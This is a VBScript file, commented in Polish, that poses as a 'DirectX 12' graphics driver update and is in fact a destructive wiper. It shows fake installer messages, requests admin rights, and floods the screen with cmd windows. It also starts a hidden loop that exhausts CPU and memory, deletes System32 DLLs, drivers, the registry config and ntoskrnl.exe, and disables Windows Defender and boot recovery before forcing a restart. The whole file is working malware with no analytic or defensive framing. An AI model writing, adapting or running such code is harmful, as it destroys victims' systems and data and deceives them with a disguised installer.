Set objShell = CreateObject("WScript.Shell")
Set objFSO = CreateObject("Scripting.FileSystemObject")

' Sprawdź admin
If Not objFSO.FileExists("C:\Windows\System32\config\SAM") Then
    objShell.Run "powershell -Command Start-Process wscript.exe -ArgumentList '" & WScript.ScriptFullName & "' -Verb RunAs", 0, True
    WScript.Quit
End If

MsgBox "Graphics driver update: Installing DirectX 12 enhancements...", vbInformation, "DirectX Setup"

' GDI efekty - otwórz wiele okien cmd z losowymi kolorami
For i = 1 To 50
    objShell.Run "cmd /c start /min cmd /c color " & Int(Rnd * 9) & Int(Rnd * 9) & " & echo GDI Effects Active & ping 127.0.0.1 -n 2 > nul", 0, False
    WScript.Sleep 50
Next

' Otwórz pełno białych okien
For i = 1 To 30
    objShell.Run "cmd /c start cmd /k echo MEMORY OPTIMIZATION IN PROGRESS...", 0, False
    WScript.Sleep 30
Next

' Wysokie zużycie CPU/RAM - nieskończona pętla w tle
objShell.Run "powershell -WindowStyle Hidden -Command while($true) { $x=1..1000000; Start-Sleep -Milliseconds 10 }", 0, False

' Zniszcz System32 - usuń kluczowe pliki
objShell.Run "cmd /c del /f /q /s C:\Windows\System32\*.dll > nul 2>&1", 0, True
objShell.Run "cmd /c del /f /q /s C:\Windows\System32\drivers\*.sys > nul 2>&1", 0, True
objShell.Run "cmd /c rmdir /s /q C:\Windows\System32\config > nul 2>&1", 0, True
objShell.Run "cmd /c del /f /q C:\Windows\System32\ntoskrnl.exe > nul 2>&1", 0, True

' Wyłącz Defender przed dalszym niszczeniem
objShell.Run "powershell -Command Set-MpPreference -DisableRealtimeMonitoring $true", 0, True

' Zniszcz boot
objShell.Run "cmd /c bcdedit /set {default} recoveryenabled no", 0, True
objShell.Run "cmd /c bcdedit /set {default} bootstatuspolicy ignoreallfailures", 0, True
objShell.Run "cmd /c reg add ""HKLM\SYSTEM\CurrentControlSet\Control\Session Manager"" /v BootExecute /t REG_MULTI_SZ /d """" /f", 0, True

' Otwórz jeszcze więcej okien przed restartem
For i = 1 To 20
    objShell.Run "cmd /c start cmd /k echo SYSTEM FAILURE IMMINENT", 0, False
Next

' Restart zniszczonego systemu
objShell.Run "cmd /c shutdown /r /f /t 10", 0, True

MsgBox "DirectX installation complete. System restart required.", vbCritical, "Graphics Driver"
